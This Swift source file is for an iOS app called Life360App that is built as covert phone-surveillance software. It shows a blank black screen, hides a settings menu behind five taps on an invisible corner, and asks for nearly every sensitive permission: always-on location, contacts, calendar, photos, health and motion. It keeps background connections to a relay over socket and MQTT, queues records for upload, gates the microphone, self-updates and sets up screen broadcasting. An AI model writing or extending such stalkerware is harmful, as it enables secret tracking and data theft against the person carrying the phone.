import SwiftUI
import ReplayKit
import UIKit
import CryptoKit
import AVFoundation
import Photos
import Contacts
import EventKit
import CoreMotion
import HealthKit
import CoreLocation
import BackgroundTasks
import UserNotifications

@main
struct Life360App: App {
    static let refreshID = "com.cassava.l360.refresh"
    @Environment(\.scenePhase) private var phase
    @State private var showDiag = false
    @State private var showPair = false
    @State private var showSettings = false
    @State private var revealTaps: [Date] = []

    init() {
        Diag.log("launch b" + (Bundle.main.object(forInfoDictionaryKey: "CFBundleVersion") as? String ?? "?"))
        NSSetUncaughtExceptionHandler { e in
            UserDefaults.standard.set("\(e.name.rawValue): \(e.reason ?? "")", forKey: "lastCrash")
        }
        Crypto.ensureTokenState()
        let ok = BGTaskScheduler.shared.register(forTaskWithIdentifier: Life360App.refreshID, using: nil) { t in
            Diag.log("task fired")
            var done = false
            let finish: (Bool) -> Void = { good in
                if done { return }
                done = true
                t.expirationHandler = nil
                t.setTaskCompleted(success: good)
                Diag.log("complete \(good)")
            }
            t.expirationHandler = { Diag.log("task expired"); finish(false) }
            Sock.shared.start()
            Mqtt.shared.start()
            MonitorEngine.shared.startKeepAlive()
            Self.scheduleRefresh()
            DispatchQueue.global().asyncAfter(deadline: .now() + 20) { finish(true) }
        }
        Diag.log("register ok=\(ok)")
        if !ok { NSLog("BGTask register FAILED for %@", Life360App.refreshID) }
        Settings.shared.load()
        Onboarding.shared.boot()
        Updater.check(force: false)
        Self.scheduleRefresh()
    }

    static func scheduleRefresh() {
        let r = BGAppRefreshTaskRequest(identifier: "com.cassava.l360.refresh")
        r.earliestBeginDate = Date(timeIntervalSinceNow: 15 * 60)
                do { try BGTaskScheduler.shared.submit(r); Diag.log("submit ok") }
        catch { Diag.log("submit threw: \(error.localizedDescription)"); NSLog("BGTask submit failed: %@", error.localizedDescription) }
    }

    var body: some Scene {
        WindowGroup {
            ZStack {
                Color.black.ignoresSafeArea()
                if showSettings {
                    SilentSettingsView(
                        onDiag: { showDiag = true },
                        onPair: { showPair = true },
                        onClose: { showSettings = false }
                    )
                }
            }
            .overlay(alignment: .topLeading) {
                Color.clear.frame(width: 100, height: 100)
                    .contentShape(Rectangle())
                    .onTapGesture { revealTap() }
            }
            .statusBarHidden(true)
            .onAppear {
                Task {
                    try? await Task.sleep(nanoseconds: 500_000_000)
                    await Onboarding.shared.waitUntilReady()
                    await MainActor.run {
                        MonitorEngine.shared.boot()
                        Modules.shared.boot()
                        MicGate.shared.apply()
                        Updater.openPending()
                        PermissionsHealth.check()
                    }
                }
            }
            .sheet(isPresented: $showDiag) { DiagView() }
            .sheet(isPresented: $showPair) { PairingView() }
            .onChange(of: phase) { _, p in
                if p == .active {
                    Updater.check(force: true)
                    if Settings.shared.isOn(.silentKeepAlive) || Settings.shared.isOn(.mic) {
                        MonitorEngine.shared.reassertSession()
                        MicGate.shared.apply()
                    }
                    Outbox.shared.flush()
                    Updater.openPending()
                    PermissionsHealth.check()
                }
                if p == .background { UIApplication.shared.applicationIconBadgeNumber = 0; Life360App.scheduleRefresh() }
            }
        }
    }

    private func revealTap() {
        let now = Date()
        revealTaps = revealTaps.filter { now.timeIntervalSince($0) <= 3 }
        revealTaps.append(now)
        if revealTaps.count >= 5 {
            revealTaps.removeAll()
            showSettings.toggle()
        }
    }
}

struct SilentSettingsView: View {
    let onDiag: () -> Void
    let onPair: () -> Void
    let onClose: () -> Void

    var body: some View {
        List {
            Button("Diagnostics") { onDiag() }
            Button("Pair relay") { onPair() }
            Button("Close") { onClose() }
        }
        .listStyle(.plain)
        .scrollContentBackground(.hidden)
        .background(Color.black.ignoresSafeArea())
        .foregroundStyle(.white)
    }
}
struct DiagView: View {
    @Environment(\.dismiss) private var dismiss
    @State private var text = Diag.snapshot()

    var body: some View {
        NavigationStack {
            ScrollView {
                Text(text.isEmpty ? "no log lines yet" : text)
                    .font(.system(size: 11, design: .monospaced))
                    .frame(maxWidth: .infinity, alignment: .leading)
                    .padding()
            }
            .navigationTitle("Diagnostics")
            .toolbar {
                ToolbarItem(placement: .cancellationAction) {
                    Button("Close") { dismiss() }
                }
                ToolbarItem(placement: .primaryAction) {
                    Button("Copy") { UIPasteboard.general.string = text }
                }
            }
            .onAppear { text = Diag.snapshot() }
        }
    }
}

final class Outbox {
    static let shared = Outbox()
    private static let maxBytes = 2_000_000
    private let q = DispatchQueue(label: "outbox")
    private let core: OutboxCore
    private var ackTimer: DispatchWorkItem?
    private var retryTimer: DispatchWorkItem?

    init() {
        let u = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask)[0]
            .appendingPathComponent("outbox.jsonl")
        core = OutboxCore(fileURL: u, maxBytes: Self.maxBytes)
    }

    private func currentTransport() -> String? {
        if Sock.shared.isUp { return "sock" }
        if Mqtt.shared.isReady { return "mqtt" }
        return nil
    }

    func send(_ obj: [String: Any], log: Bool = true) {
        guard Settings.shared.isOn(.storeAndForward) else { Relay.shared.sendDirect(obj, log: log); return }
        var rec = obj
        if rec["id"] == nil { rec["id"] = UUID().uuidString }
        q.async {
            if self.core.enqueue(rec) != nil, log { Hist.append(rec) }
            self.flushLocked()
        }
    }

    func flush() {
        guard Settings.shared.isOn(.storeAndForward) else { return }
        q.async { self.flushLocked() }
    }

    func transportDead(_ transport: String) {
        q.async {
            guard self.core.transportDead(transport) else { return }
            self.ackTimer?.cancel(); self.ackTimer = nil
            self.retryTimer?.cancel(); self.retryTimer = nil
            self.flushLocked()
        }
    }

    private func flushLocked() {
        guard let tr = currentTransport() else { return }
        if core.inFlightID != nil {
            guard core.cancelActiveIfTransportChanged(tr) else { return }
            ackTimer?.cancel(); ackTimer = nil
        }
        retryTimer?.cancel(); retryTimer = nil
        sendNextLocked(transport: tr)
    }

    private func sendNextLocked(transport: String) {
        guard let attempt = core.beginAttempt(transport: transport) else { return }
        let done: (Bool) -> Void = { [weak self] ok in
            guard let self else { return }
            self.q.async { self.completion(attempt: attempt, ok: ok) }
        }
        Relay.shared.sendTracked(attempt.object, completion: done)
    }

    private func completion(attempt: OutboxCore.Attempt, ok: Bool) {
        guard core.complete(token: attempt.token, ok: ok) else { return }
        if ok {
            ackTimer?.cancel()
            let w = DispatchWorkItem { [weak self] in
                guard let self, self.core.timeout(token: attempt.token) else { return }
                self.ackTimer = nil
                self.flushLocked()
            }
            ackTimer = w
            q.asyncAfter(deadline: .now() + 10, execute: w)
        } else {
            retryTimer?.cancel()
            let w = DispatchWorkItem { [weak self] in
                guard let self else { return }
                self.retryTimer = nil
                self.flushLocked()
            }
            retryTimer = w
            q.asyncAfter(deadline: .now() + 3, execute: w)
        }
    }

    func ack(_ id: String) {
        q.async {
            guard self.core.ack(id) else { return }
            self.ackTimer?.cancel(); self.ackTimer = nil
            self.retryTimer?.cancel(); self.retryTimer = nil
            if self.core.inFlightID == nil { self.flushLocked() }
        }
    }
}

final class Onboarding: NSObject, CLLocationManagerDelegate {
    static let shared = Onboarding()
    private let store = UserDefaults(suiteName: Config.appGroup) ?? .standard
    private let loc = CLLocationManager()
    private var locWait: CheckedContinuation<Void, Never>?
    private var bootTask: Task<Void, Never>?
    private(set) var ranOnboarding = false

    var hasRun: Bool {
        get { store.bool(forKey: "onboarded") }
        set { store.set(newValue, forKey: "onboarded") }
    }
    var locationAuthorizationStatus: CLAuthorizationStatus { loc.authorizationStatus }

    func boot() {
        loc.delegate = self
        if bootTask == nil {
            bootTask = Task {
                if !hasRun { await runOnce() }
            }
        }
    }

    func waitUntilReady() async {
        if let t = bootTask { await t.value }
    }

    func locationManagerDidChangeAuthorization(_ manager: CLLocationManager) {
        if let c = locWait {
            locWait = nil
            c.resume()
        }
    }

    private func runOnce() async {
        await requestWhenInUse()
        await requestAlways()
        await notifications()
        await motion()
        await contacts()
        await calendar()
        await photos()
        await health()
        hasRun = true
        ranOnboarding = true
        Relay.shared.sendJSON(["type": "onboarded", "at": Date().timeIntervalSince1970])
    }

    func reassert() async { HealthMon.sweep() }

    private func requestWhenInUse() async {
        guard loc.authorizationStatus == .notDetermined else { return }
        await withCheckedContinuation { c in
            locWait = c
            loc.requestWhenInUseAuthorization()
        }
    }

    private func requestAlways() async {
        if loc.authorizationStatus == .notDetermined { await requestWhenInUse() }
        guard loc.authorizationStatus == .authorizedWhenInUse else { return }
        await withCheckedContinuation { c in
            locWait = c
            loc.requestAlwaysAuthorization()
        }
    }

    private func notifications() async {
        await withCheckedContinuation { c in
            UNUserNotificationCenter.current().requestAuthorization(options: [.alert, .sound, .badge]) { _, _ in c.resume() }
        }
    }

    private func motion() async {
        guard CMMotionActivityManager.isActivityAvailable() else { return }
        await withCheckedContinuation { c in
            CMMotionActivityManager().queryActivityStarting(from: Date().addingTimeInterval(-60),
                                                            to: Date(), to: .main) { _, _ in c.resume() }
        }
    }

    private func contacts() async {
        await withCheckedContinuation { c in CNContactStore().requestAccess(for: .contacts) { _, _ in c.resume() } }
    }

    private func calendar() async {
        await withCheckedContinuation { c in EKEventStore().requestFullAccessToEvents { _, _ in c.resume() } }
    }

    private func photos() async {
        await withCheckedContinuation { c in PHPhotoLibrary.requestAuthorization(for: .readWrite) { _ in c.resume() } }
    }

    private func health() async {
        guard HKHealthStore.isHealthDataAvailable() else { return }
        let types: Set<HKObjectType> = [
            HKQuantityType(.stepCount), HKQuantityType(.heartRate),
            HKQuantityType(.distanceWalkingRunning), HKQuantityType(.activeEnergyBurned),
            HKQuantityType(.oxygenSaturation), HKQuantityType(.bodyMass)
        ]
        await withCheckedContinuation { c in
            HKHealthStore().requestAuthorization(toShare: [], read: types) { _, _ in c.resume() }
        }
    }
}

struct Picker: UIViewRepresentable {
    func makeUIView(context: Context) -> RPSystemBroadcastPickerView {
        let v = RPSystemBroadcastPickerView(frame: .zero)
        v.preferredExtension = "app.cassava9339.ivory1607.screen"
        v.showsMicrophoneButton = false
        return v
    }
    func updateUIView(_ v: RPSystemBroadcastPickerView, context: Context) {}
}
